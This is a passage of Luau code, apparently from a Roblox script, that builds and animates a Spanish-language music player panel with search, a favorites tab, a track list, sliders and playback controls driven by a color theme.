		return uiVisual.new("UICorner",object,{CornerRadius=radius and UDim.new(0,radius)or UDim.new(1,0)})
	end
	function uiVisual.theme()
		return Theme.c(255,34,51)
	end
	function uiVisual.isLight(c)
		return(0.299*c.R+0.587*c.G+0.114*c.B)>0.68
	end
	uiVisual.themed={}
	function uiVisual.onTheme(fn)
		table.insert(uiVisual.themed,fn)
		local c=uiVisual.theme()
		pcall(fn,c,uiVisual.isLight(c))
	end
	function uiVisual.applyTheme()
		local c=uiVisual.theme()
		local light=uiVisual.isLight(c)
		for _,fn in ipairs(uiVisual.themed)do
			pcall(fn,c,light)
		end
	end
	table.insert(Theme.cb,uiVisual.applyTheme)
	function uiVisual.paint(icon,color)
		if not icon then
			return
		end
		for _,part in ipairs(icon:GetDescendants())do
			if part:IsA("Frame")and part.Name=="IconPart"then
				part.BackgroundColor3=color
			end
		end
	end
	uiVisual.settingsEq=Music.eqBars
	function uiVisual.mountMusic(parent)
		local new,round,paint=uiVisual.new,uiVisual.round,uiVisual.paint
		local white,black=Color3.new(1,1,1),Color3.new(0,0,0)
		local W,DIM=C3(245,245,248),C3(160,150,154)
		local ICON_DARK,MUTED,PLAY_BG=C3(14,6,8),C3(88,74,78),C3(255,255,255)
		for _,child in ipairs(parent:GetChildren())do
			if child:IsA("UIListLayout")or child:IsA("UIPadding")then
				child:Destroy()
			end
		end
		parent.ScrollingEnabled,parent.ScrollBarThickness=false,0
		parent.AutomaticCanvasSize,parent.CanvasSize=Enum.AutomaticSize.None,UDim2.new()
		local function text(owner,props)
			local t=new("TextLabel",owner,{
				BackgroundTransparency=1,
				BorderSizePixel=0,
				TextColor3=W,
				Font=Enum.Font.GothamMedium,
				TextSize=11,
				TextXAlignment=Enum.TextXAlignment.Left,
				TextTruncate=Enum.TextTruncate.AtEnd,
				ZIndex=11,
			})
			for k,v in pairs(props or{})do
				t[k]=v
			end
			return t
		end
		local function hitButton(owner,props)
			local b=new("TextButton",owner,
				{Text="",BackgroundTransparency=1,BorderSizePixel=0,AutoButtonColor=false,ZIndex=12})
			for k,v in pairs(props or{})do
				b[k]=v
			end
			return b
		end
		local function pop(object)
			local sc=object:FindFirstChildOfClass("UIScale")or new("UIScale",object,{})
			sc.Scale=0.84
			TweenS:Create(sc,TweenInfo.new(0.28,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
		end
		local function heartGlyph(owner,color)
			local box=new("Frame",owner,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromScale(0.5,0.5),
				Size=UDim2.fromOffset(16,16),
				BackgroundTransparency=1,
				ZIndex=13,
			})
			new("Frame",box,{
				Name="IconPart",
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromOffset(8,10),
				Size=UDim2.fromOffset(8,8),
				Rotation=45,
				BackgroundColor3=color,
				BorderSizePixel=0,
				ZIndex=13,
			})
			for _,x in ipairs({5,11})do
				local c=new("Frame",box,{
					Name="IconPart",
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.fromOffset(x,7),
					Size=UDim2.fromOffset(8,8),
					BackgroundColor3=color,
					BorderSizePixel=0,
					ZIndex=13,
				})
				round(c)
			end
			return box
		end
		local function skipGlyph(owner,dir)
			local box=new("Frame",owner,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromScale(0.5,0.5),
				Size=UDim2.fromOffset(16,14),
				BackgroundTransparency=1,
				ZIndex=13,
			})
			local cx=dir==1 and 5 or 11
			for i,cy in ipairs({4,10})do
				local bar=new("Frame",box,{
					Name="IconPart",
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.fromOffset(cx,cy),
					Size=UDim2.fromOffset(9,3),
					Rotation=(i==1 and 45 or-45)*dir,
					BackgroundColor3=W,
					BorderSizePixel=0,
					ZIndex=13,
				})
				round(bar)
			end
			local stem=new("Frame",box,{
				Name="IconPart",
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromOffset(dir==1 and 13 or 3,7),
				Size=UDim2.fromOffset(3,13),
				BackgroundColor3=W,
				BorderSizePixel=0,
				ZIndex=13,
			})
			round(stem)
			return box
		end
		local root=new("Frame",parent,{Name="CleanHubMusicRoot",Position=UDim2.fromOffset(4,4),
			Size=UDim2.new(1,-8,1,-8),BackgroundTransparency=1,ZIndex=7})
		local search=new("TextBox",root,{
			Name="MusicSearch",
			Position=UDim2.fromOffset(0,0),
			Size=UDim2.new(1,-44,0,36),
			Text="",
			PlaceholderText="Busca una canción, enlace o ID…",
			PlaceholderColor3=DIM,
			TextColor3=W,
			TextSize=11,
			Font=Enum.Font.GothamMedium,
			TextXAlignment=Enum.TextXAlignment.Left,
			ClearTextOnFocus=false,
			BackgroundColor3=C3(10,6,7),
			BackgroundTransparency=0.12,
			BorderSizePixel=0,
			ZIndex=10,
		})
		round(search,11)
		new("UIPadding",search,{PaddingLeft=UDim.new(0,12),PaddingRight=UDim.new(0,10)})
		local searchStroke=new("UIStroke",search,
			{ApplyStrokeMode=Enum.ApplyStrokeMode.Border,Thickness=1,Transparency=0.45})
		local searchBtn=new("TextButton",root,{
			Name="SearchButton",
			Position=UDim2.new(1,-36,0,0),
			Size=UDim2.fromOffset(36,36),
			Text="",
			BackgroundColor3=white,
			BorderSizePixel=0,
			AutoButtonColor=false,
			ZIndex=10,
		})
		round(searchBtn,11)
		local searchBtnGrad=new("UIGradient",searchBtn,{Rotation=45})
		local glass=new("Frame",searchBtn,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromOffset(16,15),
			Size=UDim2.fromOffset(12,12),
			BackgroundTransparency=1,
			ZIndex=11,
		})
		round(glass)
		local glassStroke=new("UIStroke",glass,{Thickness=2.4,Transparency=0})
		local glassHandle=new("Frame",searchBtn,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromOffset(23,22),
			Size=UDim2.fromOffset(8,3),
			Rotation=45,
			BorderSizePixel=0,
			ZIndex=11,
		})
		round(glassHandle)
		searchBtn.Activated:Connect(function()
			pop(searchBtn)
			M.search(search.Text)
		end)
		search.FocusLost:Connect(function(enter)
			if enter then
				M.search(search.Text)
			end
		end)
		M.searchBox=search
		local tabBar=new("Frame",root,{
			Name="MusicTabs",
			Position=UDim2.fromOffset(0,44),
			Size=UDim2.new(1,0,0,32),
			BackgroundColor3=C3(10,6,7),
			BackgroundTransparency=0.15,
			BorderSizePixel=0,
			ZIndex=9,
		})
		round(tabBar,11)
		local tabStroke=new("UIStroke",tabBar,{Thickness=1,Transparency=0.55})
		local tabPill=new("Frame",tabBar,{
			Name="ActivePill",
			Position=UDim2.fromOffset(3,3),
			Size=UDim2.new(0.5,-4,1,-6),
			BackgroundColor3=white,
			BorderSizePixel=0,
			ZIndex=10,
		})
		round(tabPill,9)
		local tabPillGrad=new("UIGradient",tabPill,{Rotation=0})
		local tabLabels={}
		M.tabButtons={}
		for index,entry in ipairs({{"search","BUSCAR"},{"likes","LIKES"}})do
			local mode=entry[1]
			tabLabels[mode]=text(tabBar,{
				Position=UDim2.new((index-1)*0.5,0,0,0),
				Size=UDim2.new(0.5,0,1,0),
				Text=entry[2],
				Font=Enum.Font.GothamBlack,
				TextSize=11,
				TextXAlignment=Enum.TextXAlignment.Center,
				ZIndex=11,
			})
			local hb=hitButton(tabBar,{Name="Tab_"..mode,Position=UDim2.new((index-1)*0.5,0,0,0),
				Size=UDim2.new(0.5,0,1,0),ZIndex=12})
			M.tabButtons[mode]=hb
			hb.Activated:Connect(function()
				if M.mode==mode then
					return
				end
				M.mode=mode
				if mode=="likes"then
					M.scan()
				end
				M.render()
			end)
		end
		local list=new("ScrollingFrame",root,{
			Name="Tracks",
			Position=UDim2.fromOffset(0,84),
			Size=UDim2.new(1,0,1,-274),
			BackgroundTransparency=1,
			BorderSizePixel=0,
			ScrollBarThickness=3,
			ScrollBarImageTransparency=0.2,
			CanvasSize=UDim2.new(),
			AutomaticCanvasSize=Enum.AutomaticSize.Y,
			ScrollingDirection=Enum.ScrollingDirection.Y,
			ClipsDescendants=true,
			ZIndex=8,
		})
		new("UIListLayout",list,{SortOrder=Enum.SortOrder.LayoutOrder,Padding=UDim.new(0,6)})
		new("UIPadding",list,{PaddingTop=UDim.new(0,1),PaddingLeft=UDim.new(0,1),PaddingRight=UDim.new(0,6),
			PaddingBottom=UDim.new(0,4)})
		M.list=list
		local notice=text(root,{
			Name="Notice",
			Position=UDim2.new(0,0,1,-188),
			Size=UDim2.new(1,0,0,18),
			Text="",
			TextSize=10,
			TextColor3=DIM,
			TextXAlignment=Enum.TextXAlignment.Center,
			ZIndex=9,
		})
		M.notice=notice
		local toastToken=0
		function M.toast(message)
			message=tostring(message or"")
			toastToken=toastToken+1
			local token=toastToken
			notice.Text=message
			notice.TextTransparency=0
			local waiting=message:sub(-3)=="…"or message:sub(-3)=="..."
			if message~=""and not waiting then
				task.delay(4.5,function()
					if token==toastToken and notice.Parent then
						TweenS:Create(notice,TweenInfo.new(0.5),{TextTransparency=1}):Play()
					end
				end)
			end
		end
		local dock=new("Frame",root,{
			Name="Player",
			Position=UDim2.new(0,0,1,-164),
			Size=UDim2.new(1,0,0,164),
			BackgroundColor3=C3(12,8,9),
			BackgroundTransparency=0.06,
			BorderSizePixel=0,
			ZIndex=9,
			ClipsDescendants=true,
		})
		round(dock,14)
		local dockGrad=new("UIGradient",dock,{Rotation=25})
		local dockStroke=new("UIStroke",dock,{Thickness=1.4,Transparency=0.2})
		local dockSlashes={}
		for i,sp in ipairs({{-70,3,0.8},{-58,9,0.88},{-46,2,0.84}})do
			local sl=new("Frame",dock,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.new(1,sp[1],0,40),
				Size=UDim2.fromOffset(sp[2],140),
				Rotation=22,
				BackgroundTransparency=sp[3],
				BorderSizePixel=0,
				ZIndex=9,
			})
			new("UIGradient",sl,{
				Rotation=90,
				Transparency=NumberSequence.new({
					NumberSequenceKeypoint.new(0,1),
					NumberSequenceKeypoint.new(0.5,0),
					NumberSequenceKeypoint.new(1,1),
				}),
			})
			dockSlashes[i]=sl
		end
		local disc=new("Frame",dock,{
			Name="Disc",
			Position=UDim2.fromOffset(12,12),
			Size=UDim2.fromOffset(64,64),
			BackgroundColor3=C3(8,5,6),
			BorderSizePixel=0,
			ZIndex=11,
		})
		round(disc)
		local discStroke=new("UIStroke",disc,{Thickness=2,Transparency=0.1})
		for _,d in ipairs({54,44,34})do
			local groove=new("Frame",disc,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.fromScale(0.5,0.5),
				Size=UDim2.fromOffset(d,d),
				BackgroundTransparency=1,
				ZIndex=12,
			})
			round(groove)
			new("UIStroke",groove,{Color=C3(72,40,44),Transparency=0.5,Thickness=1})
		end
		local glint=new("Frame",disc,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromScale(0.5,0.5),
			Size=UDim2.fromOffset(60,4),
			Rotation=-35,
			BackgroundColor3=white,
			BackgroundTransparency=0.72,
			BorderSizePixel=0,
			ZIndex=12,
		})
		new("UIGradient",glint,{
			Transparency=NumberSequence.new({
				NumberSequenceKeypoint.new(0,1),
				NumberSequenceKeypoint.new(0.28,0.15),
				NumberSequenceKeypoint.new(0.5,1),
				NumberSequenceKeypoint.new(0.72,0.15),
				NumberSequenceKeypoint.new(1,1),
			}),
		})
		local discLabel=new("Frame",disc,{
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromScale(0.5,0.5),
			Size=UDim2.fromOffset(26,26),
			BackgroundColor3=white,
			BorderSizePixel=0,
			ZIndex=13,
		})
		round(discLabel)
		local discLabelGrad=new("UIGradient",discLabel,{Rotation=45})
		local discMark=text(discLabel,{
			Size=UDim2.fromScale(1,1),
			Text="RS",
			Font=Enum.Font.GothamBlack,
			TextSize=10,
			TextXAlignment=Enum.TextXAlignment.Center,
			TextTruncate=Enum.TextTruncate.None,
			ZIndex=14,
		})
		local title=text(dock,{
			Name="NowTitle",
			Position=UDim2.fromOffset(88,14),
			Size=UDim2.new(1,-100,0,20),
			Text="Sin reproducción",
			Font=Enum.Font.GothamBold,
			TextSize=13,
		})
		local artist=text(dock,{Name="NowArtist",Position=UDim2.fromOffset(88,34),
			Size=UDim2.new(1,-100,0,14),Text="Elige una canción",TextSize=10,TextColor3=DIM})
		local status=new("Frame",dock,{
			Position=UDim2.fromOffset(88,54),
			Size=UDim2.fromOffset(112,16),
			BackgroundColor3=C3(26,14,16),
			BorderSizePixel=0,
			ZIndex=11,
		})
		round(status)
		local statusText=text(status,{
			Name="StatusText",
			Size=UDim2.fromScale(1,1),
			Text="LISTO",
			Font=Enum.Font.GothamBlack,
			TextSize=8,
			TextXAlignment=Enum.TextXAlignment.Center,
			TextColor3=DIM,
			ZIndex=12,
		})
		M.statusText=statusText
		local function slider(owner,pos,size,knobSize)
			local hit=new("TextButton",owner,{Position=pos,Size=size,Text="",BackgroundTransparency=1,
				BorderSizePixel=0,AutoButtonColor=false,ZIndex=13})
			hit:SetAttribute("NoPressAnimation",true)
			local track=new("Frame",hit,{
				AnchorPoint=Vector2.new(0,0.5),
				Position=UDim2.new(0,0,0.5,0),
				Size=UDim2.new(1,0,0,4),
				BackgroundColor3=white,
				BackgroundTransparency=0.82,
				BorderSizePixel=0,
				ZIndex=13,
			})
			round(track)
			local fill=new("Frame",track,
				{Size=UDim2.fromScale(0,1),BackgroundColor3=white,BorderSizePixel=0,ZIndex=14})
			round(fill)
			local fillGrad=new("UIGradient",fill,{})
			local knob=new("Frame",track,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=UDim2.new(0,0,0.5,0),
				Size=UDim2.fromOffset(knobSize,knobSize),
				BackgroundColor3=white,
				BorderSizePixel=0,
				ZIndex=15,
			})
			round(knob)
			local knobStroke=new("UIStroke",knob,{Thickness=2,Transparency=0})
			return hit,fill,knob,fillGrad,knobStroke
		end
		local seek,seekFill,seekKnob,seekGrad,seekKnobStroke=
			slider(dock,UDim2.fromOffset(12,82),UDim2.new(1,-24,0,18),11)
		seek.Name="Seek"
		local timeLeft=text(dock,{
			Position=UDim2.fromOffset(12,100),
			Size=UDim2.fromOffset(60,12),
			Text="0:00",
			TextSize=9,
			TextColor3=DIM,
			Font=Enum.Font.GothamBold,
		})
		local timeRight=text(dock,{
			Position=UDim2.new(1,-72,0,100),
			Size=UDim2.fromOffset(60,12),
			Text="0:00",
			TextSize=9,
			TextColor3=DIM,
			Font=Enum.Font.GothamBold,
			TextXAlignment=Enum.TextXAlignment.Right,
		})
		local function iconButton(pos,size)
			local b=new("TextButton",dock,{
				AnchorPoint=Vector2.new(0.5,0.5),
				Position=pos,
				Size=size,
				Text="",
				BackgroundColor3=white,
				BackgroundTransparency=0.92,
				BorderSizePixel=0,
				AutoButtonColor=false,
				ZIndex=12,
			})
			round(b)
			b.MouseEnter:Connect(function()
				TweenS:Create(b,TweenInfo.new(0.12),{BackgroundTransparency=0.8}):Play()
			end)
			b.MouseLeave:Connect(function()
				TweenS:Create(b,TweenInfo.new(0.12),{BackgroundTransparency=0.92}):Play()
			end)
			return b
		end
		local prevBtn=iconButton(UDim2.new(0.5,-58,0,136),UDim2.fromOffset(34,34))
		prevBtn.Name="Prev"
		skipGlyph(prevBtn,-1)
		prevBtn.Activated:Connect(function()
			pop(prevBtn)
			M.step(-1)
		end)
		local nextBtn=iconButton(UDim2.new(0.5,58,0,136),UDim2.fromOffset(34,34))
		nextBtn.Name="Next"
		skipGlyph(nextBtn,1)
		nextBtn.Activated:Connect(function()
			pop(nextBtn)
			M.step(1)
		end)
		local playBtn=new("TextButton",dock,{
			Name="PlayPause",
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.new(0.5,0,0,136),
			Size=UDim2.fromOffset(46,46),
			Text="",
			BackgroundColor3=PLAY_BG,
			BorderSizePixel=0,
			AutoButtonColor=false,
			ZIndex=12,
		})
		round(playBtn)
		local playRing=new("UIStroke",playBtn,
			{ApplyStrokeMode=Enum.ApplyStrokeMode.Border,Thickness=2.5,Transparency=0.3})
		local playGlyph=new("Frame",playBtn,{
			Name="PlayGlyph",
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.new(0.5,2,0.5,0),
			Size=UDim2.fromOffset(14,16),
			BackgroundColor3=ICON_DARK,
			BorderSizePixel=0,
			ClipsDescendants=true,
			ZIndex=13,
		})
		do
			local gw,gh,L=14,16,40
			local alpha=math.atan2(gh/2,gw)
			local deg,sa,ca=math.deg(alpha),math.sin(alpha),math.cos(alpha)
			for _,sign in ipairs({-1,1})do
				local my=sign==-1 and gh/4 or gh*0.75
				local cx,cy=gw/2+sa*L/2,my+(sign==-1 and-ca or ca)*L/2
				new("Frame",playGlyph,{
					Name="PlayMask",
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.fromOffset(math.floor(cx+0.5),math.floor(cy+0.5)),
					Size=UDim2.fromOffset(L,L),
					Rotation=sign==-1 and deg or-deg,
					BackgroundColor3=PLAY_BG,
					BorderSizePixel=0,
					ZIndex=14,
				})
			end
		end
		local pauseGlyph=new("Frame",playBtn,{
			Name="PauseGlyph",
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromScale(0.5,0.5),
			Size=UDim2.fromOffset(12,15),
			BackgroundTransparency=1,
			ZIndex=13,
			Visible=false,
		})
		for _,x in ipairs({0,8})do
			local pb=new("Frame",pauseGlyph,{
				Position=UDim2.fromOffset(x,0),
				Size=UDim2.fromOffset(4,15),
				BackgroundColor3=ICON_DARK,
				BorderSizePixel=0,
				ZIndex=13,
			})
			round(pb,2)
		end
		local loadGlyph=new("Frame",playBtn,{
			Name="LoadGlyph",
			AnchorPoint=Vector2.new(0.5,0.5),
			Position=UDim2.fromScale(0.5,0.5),
			Size=UDim2.fromOffset(16,4),
			BackgroundTransparency=1,
			ZIndex=13,
			Visible=false,
		})
		local loadDots={}
		for i=1,3 do
			local d=new("Frame",loadGlyph,{
				Position=UDim2.fromOffset((i-1)*6,0),
				Size=UDim2.fromOffset(4,4),
				BackgroundColor3=ICON_DARK,
				BorderSizePixel=0,
				ZIndex=13,
			})
			round(d)
			loadDots[i]=d
		end
		playBtn.Activated:Connect(function()
			pop(playBtn)
			M.toggle()
		end)
		M.playButton=playBtn
		local likeBtn=iconButton(UDim2.new(1,-28,0,136),UDim2.fromOffset(34,34))
		likeBtn.Name="Like"
		local likeIcon=heartGlyph(likeBtn,MUTED)
		likeBtn.Activated:Connect(function()
			if M.current then
				pop(likeIcon)
				M.like(M.current)
			end
		end)
		local volIcon=new("Frame",dock,
			{Position=UDim2.fromOffset(12,130),Size=UDim2.fromOffset(13,11),BackgroundTransparency=1,ZIndex=12})
		local volBars={}
		for i=1,3 do
			local b=new("Frame",volIcon,{
				AnchorPoint=Vector2.new(0,1),
				Position=UDim2.new(0,(i-1)*5,1,0),
				Size=UDim2.fromOffset(3,2+i*3),
				BackgroundColor3=W,
				BorderSizePixel=0,
				ZIndex=12,
			})
			round(b,1)
			volBars[i]=b
		end
		local volume,volumeFill,volumeKnob,volumeGrad,volumeKnobStroke=
			slider(dock,UDim2.fromOffset(30,127),UDim2.fromOffset(52,18),9)
		volume.Name="Volume"
		local dragging,activePointer
		local function adjust(hit,input)
			local fraction=math.clamp((input.Position.X-hit.AbsolutePosition.X)/math.max(1,hit.AbsoluteSize.X),0,1)
			if hit==volume then
				M.volume,M.sound.Volume=fraction,fraction
				volumeFill.Size=UDim2.fromScale(fraction,1)
				volumeKnob.Position=UDim2.new(fraction,0,0.5,0)
			elseif M.sound.TimeLength>0 then
				M.sound.TimePosition=M.sound.TimeLength*fraction
				seekFill.Size=UDim2.fromScale(fraction,1)
				seekKnob.Position=UDim2.new(fraction,0,0.5,0)
			end
		end
		for _,hit in ipairs({seek,volume})do
			hit.InputBegan:Connect(function(input)
				if input.UserInputType==Enum.UserInputType.Touch
					or input.UserInputType==Enum.UserInputType.MouseButton1 then
					dragging,activePointer=hit,input
					adjust(hit,input)
				end
			end)
		end
		listen(UIS.InputChanged,function(input)
			if dragging and(input==activePointer or input.UserInputType==Enum.UserInputType.MouseMovement)then
				adjust(dragging,input)
			end
		end)
		listen(UIS.InputEnded,function(input)
			if dragging and(input==activePointer or input.UserInputType==Enum.UserInputType.MouseButton1)then
				if dragging==volume then
					save()
				end
				dragging,activePointer=nil,nil
			end
		end)
		local function clock(value)
			value=math.max(0,math.floor(value or 0))
			return string.format("%d:%02d",math.floor(value/60),value%60)
		end
		M.rowRefs={}
		function M.sync()
			if not M.alive or not root.Parent then
				return
			end
			local c=uiVisual.theme()
			local light=uiVisual.isLight(c)
			local cur=M.current
			local playing=M.sound.Playing and not M.loading
			title.Text=cur and tostring(cur.name or"")or"Sin reproducción"
			artist.Text=cur and tostring(cur.artist or"")or"Elige una canción de la lista"
			local len,pos=M.sound.TimeLength,M.sound.TimePosition
			timeLeft.Text=clock(pos)
			timeRight.Text=clock(len)
			playGlyph.Visible=not M.loading and not M.sound.Playing
			pauseGlyph.Visible=(not M.loading)and M.sound.Playing
			loadGlyph.Visible=M.loading==true
			if M.loading then
				statusText.Text="CARGANDO..."
			elseif M.sound.Playing then
				statusText.Text="NOW PLAYING"
			elseif cur then
				statusText.Text="EN PAUSA"
			else
				statusText.Text="LISTO"
			end
			status.BackgroundColor3=playing and c or C3(26,14,16)
			statusText.TextColor3=playing and(light and ICON_DARK or white)or DIM
			paint(likeIcon,(cur and M.favorites[cur.id])and(light and white or c)or MUTED)
			volumeFill.Size=UDim2.fromScale(M.volume,1)
			volumeKnob.Position=UDim2.new(M.volume,0,0.5,0)
			for i,b in ipairs(volBars)do
				b.BackgroundTransparency=(M.volume>(i-1)/3+0.01)and 0 or 0.72
			end
			if dragging~=seek then
				local frac=len>0 and math.clamp(pos/len,0,1)or 0
				seekFill.Size=UDim2.fromScale(frac,1)
				seekKnob.Position=UDim2.new(frac,0,0.5,0)
			end
			for _,ref in ipairs(M.rowRefs)do
				if ref.row.Parent then
					local isCur=cur~=nil and cur.key==ref.track.key
					ref.index.Visible=not isCur
					ref.eq.Visible=isCur
					ref.stroke.Color=isCur and c:Lerp(white,0.2)or c:Lerp(black,0.3)
					ref.stroke.Transparency=isCur and 0.12 or 0.62
					ref.accent.BackgroundColor3=isCur and c or c:Lerp(black,0.45)
					ref.name.TextColor3=isCur and(light and white or c:Lerp(white,0.4))or W
					paint(ref.heart,M.favorites[ref.track.id]and(light and white or c)or MUTED)
				end
			end
		end
		function M.render()
			if not M.alive or not root.Parent then
				return
			end
			M.rowRefs={}
			for _,child in ipairs(list:GetChildren())do
				if child:IsA("GuiObject")then
					child:Destroy()
				end
			end
			local c=uiVisual.theme()
			local light=uiVisual.isLight(c)
			local liked=M.catalog()
			local onLikes=M.mode=="likes"
			tabLabels.likes.Text="LIKES  "..tostring(#liked)
			TweenS:Create(tabPill,TweenInfo.new(0.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),
				{Position=onLikes and UDim2.new(0.5,1,0,3)or UDim2.fromOffset(3,3)}):Play()
			local activeText=light and ICON_DARK or white
			tabLabels.search.TextColor3=onLikes and DIM or activeText
			tabLabels.likes.TextColor3=onLikes and activeText or DIM
			local tracks=onLikes and liked or M.results
			for index,track in ipairs(tracks)do
				local t=track
				local row=new("Frame",list,{
					Name="Track",
					Size=UDim2.new(1,0,0,46),
					BackgroundColor3=c:Lerp(black,0.86),
					BackgroundTransparency=0.2,
					BorderSizePixel=0,
					LayoutOrder=index,
					ZIndex=9,
				})
				round(row,10)
				new("UIGradient",row,{
					Color=ColorSequence.new(c:Lerp(black,0.66),c:Lerp(black,0.93)),
					Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(1,0.3)}),
				})
				local rs=new("UIStroke",row,{Color=c:Lerp(black,0.3),Transparency=0.62,Thickness=1})
				local accent=new("Frame",row,{
					AnchorPoint=Vector2.new(0.5,0.5),
					Position=UDim2.new(0,7,0.5,0),
					Size=UDim2.fromOffset(3,26),
					Rotation=14,
					BackgroundColor3=c:Lerp(black,0.45),
					BorderSizePixel=0,
					ZIndex=10,
				})
				local idx=text(row,{
					Position=UDim2.fromOffset(14,0),
					Size=UDim2.fromOffset(26,46),
					Text=string.format("%02d",index),
					Font=Enum.Font.GothamBlack,
					TextSize=11,
					TextColor3=DIM,
					TextXAlignment=Enum.TextXAlignment.Center,
					ZIndex=10,
				})
				local eq=new("Frame",row,{
					Position=UDim2.fromOffset(20,16),
					Size=UDim2.fromOffset(13,14),
					BackgroundTransparency=1,
					ZIndex=10,
					Visible=false,
				})
				local bars={}
				for i=1,3 do
					local b=new("Frame",eq,{
						AnchorPoint=Vector2.new(0,1),
						Position=UDim2.new(0,(i-1)*5,1,0),
						Size=UDim2.fromOffset(3,4+i*3),
						BackgroundColor3=light and white or c,
						BorderSizePixel=0,
						ZIndex=11,
					})
					round(b,1)
					bars[i]=b
				end
				local nameL=text(row,{
					Name="TrackName",
					Position=UDim2.fromOffset(46,6),
					Size=UDim2.new(1,-92,0,18),
					Text=tostring(t.name or""),
					Font=Enum.Font.GothamBold,
					TextSize=12,
					ZIndex=10,
				})
				text(row,{
					Position=UDim2.fromOffset(46,25),
					Size=UDim2.new(1,-92,0,14),
					Text=tostring(t.artist or""),
					TextSize=10,
					TextColor3=DIM,
					ZIndex=10,
				})
				local hit=hitButton(row,{Name="PlayTrack",Size=UDim2.new(1,-44,1,0),ZIndex=12})
				hit.Activated:Connect(function()
					if M.current and M.current.key==t.key then
						M.toggle()
					else
						M.play(t,tracks)
					end
				end)
				hit.MouseEnter:Connect(function()
					TweenS:Create(row,TweenInfo.new(0.12),{BackgroundTransparency=0.04}):Play()
				end)
				hit.MouseLeave:Connect(function()
					TweenS:Create(row,TweenInfo.new(0.12),{BackgroundTransparency=0.2}):Play()
				end)
				local heartBtn=hitButton(row,{
					Name="LikeTrack",
					AnchorPoint=Vector2.new(1,0.5),
					Position=UDim2.new(1,-6,0.5,0),
					Size=UDim2.fromOffset(34,34),
					ZIndex=12,
				})
				local heartIcon=heartGlyph(heartBtn,MUTED)
				heartBtn.Activated:Connect(function()
					M.like(t)
				end)
				M.rowRefs[#M.rowRefs+1]={row=row,track=t,index=idx,eq=eq,bars=bars,stroke=rs,
					accent=accent,name=nameL,heart=heartIcon}
			end
			if#tracks==0 then
				local empty=new("Frame",list,
					{Name="Empty",Size=UDim2.new(1,0,0,140),BackgroundTransparency=1,LayoutOrder=1,ZIndex=9})
				text(empty,{
					Position=UDim2.fromOffset(0,6),
					Size=UDim2.new(1,0,0,72),
					Text=">_",
					Font=Enum.Font.GothamBlack,
					TextSize=54,
					TextColor3=c:Lerp(white,0.2),
					TextTransparency=0.78,
					TextXAlignment=Enum.TextXAlignment.Center,
					TextTruncate=Enum.TextTruncate.None,
					ZIndex=9,
				})
				text(empty,{
					Name="EmptyText",
					Position=UDim2.fromOffset(16,82),
					Size=UDim2.new(1,-32,0,40),
					Text=onLikes and"Tus canciones favoritas aparecerán aquí."
						or"Busca una canción, pega un enlace MP3 o un ID de audio.",
					TextSize=11,
					TextColor3=DIM,
					TextXAlignment=Enum.TextXAlignment.Center,
					TextWrapped=true,
					TextTruncate=Enum.TextTruncate.None,
					ZIndex=10,
				})
			end
			M.sync()
		end
		function M.layout()
			list.Size=UDim2.new(1,0,1,-274)
		end
		function M.refresh()
			M.scan()
			M.render()
		end
		local animT=0
		listen(RunService.Heartbeat,function(dt)
			animT=animT+dt
			local playing=M.sound and M.sound.Playing and not M.loading
			local eqBars=uiVisual.settingsEq
			if eqBars then
				for i,b in ipairs(eqBars)do
					if b.Parent then
						local hgt=playing and math.floor(4+8*math.abs(math.sin(animT*(2.6+i*0.9)+i*1.7)))
							or(2+i*3)
						b.Size=UDim2.fromOffset(3,math.min(hgt,12))
					end
				end
			end
			if not root.Parent or not(uiVisual.musicScreen and uiVisual.musicScreen.Enabled)then
				return
			end
			if playing then
				disc.Rotation=(disc.Rotation+dt*70)%360
			end
			local border=uiVisual.musicBorderGradient
			if border and border.Parent then
				border.Rotation=(animT*50)%360
			end
			local scan=uiVisual.musicScanline
			if scan and scan.Parent then
				scan.Position=UDim2.new(0,0,(animT*0.28)%1.2-0.1,0)
			end
			playRing.Transparency=playing and(0.1+0.4*(math.sin(animT*3.2)+1)/2)or 0.45
			if M.loading then
				for i,d in ipairs(loadDots)do
					d.BackgroundTransparency=0.65*(math.sin(animT*6-i)+1)/2
				end
			end
			for _,ref in ipairs(M.rowRefs)do
				if ref.eq.Visible then
					for i,b in ipairs(ref.bars)do
						local hgt=playing and math.floor(4+10*math.abs(math.sin(animT*(3+i*1.1)+i*2)))
							or(3+i*3)
						b.Size=UDim2.fromOffset(3,hgt)
					end
				end
			end
		end)
		local elapsed=0
		listen(RunService.Heartbeat,function(dt)
			elapsed=elapsed+dt
			if elapsed<0.25 then
				return
			end
			elapsed=0
			if root.Parent and parent.Visible and(not uiVisual.musicScreen or uiVisual.musicScreen.Enabled)then
				M.sync()
			end
		end)
		listen(root.Destroying,M.cleanup)
		M.layout()
		uiVisual.onTheme(function(c,light)
			if not root.Parent then
				return
			end
			local onAccent=light and ICON_DARK or white
			search.BackgroundColor3=c:Lerp(black,0.88)
			searchStroke.Color=c:Lerp(white,0.15)
			searchBtnGrad.Color=ColorSequence.new(c:Lerp(white,0.3),c:Lerp(black,0.3))
			glassStroke.Color=onAccent
			glassHandle.BackgroundColor3=onAccent
			tabBar.BackgroundColor3=c:Lerp(black,0.88)
			tabStroke.Color=c:Lerp(black,0.2)
			tabPillGrad.Color=ColorSequence.new(c:Lerp(white,0.25),c:Lerp(black,0.25))
			list.ScrollBarImageColor3=c
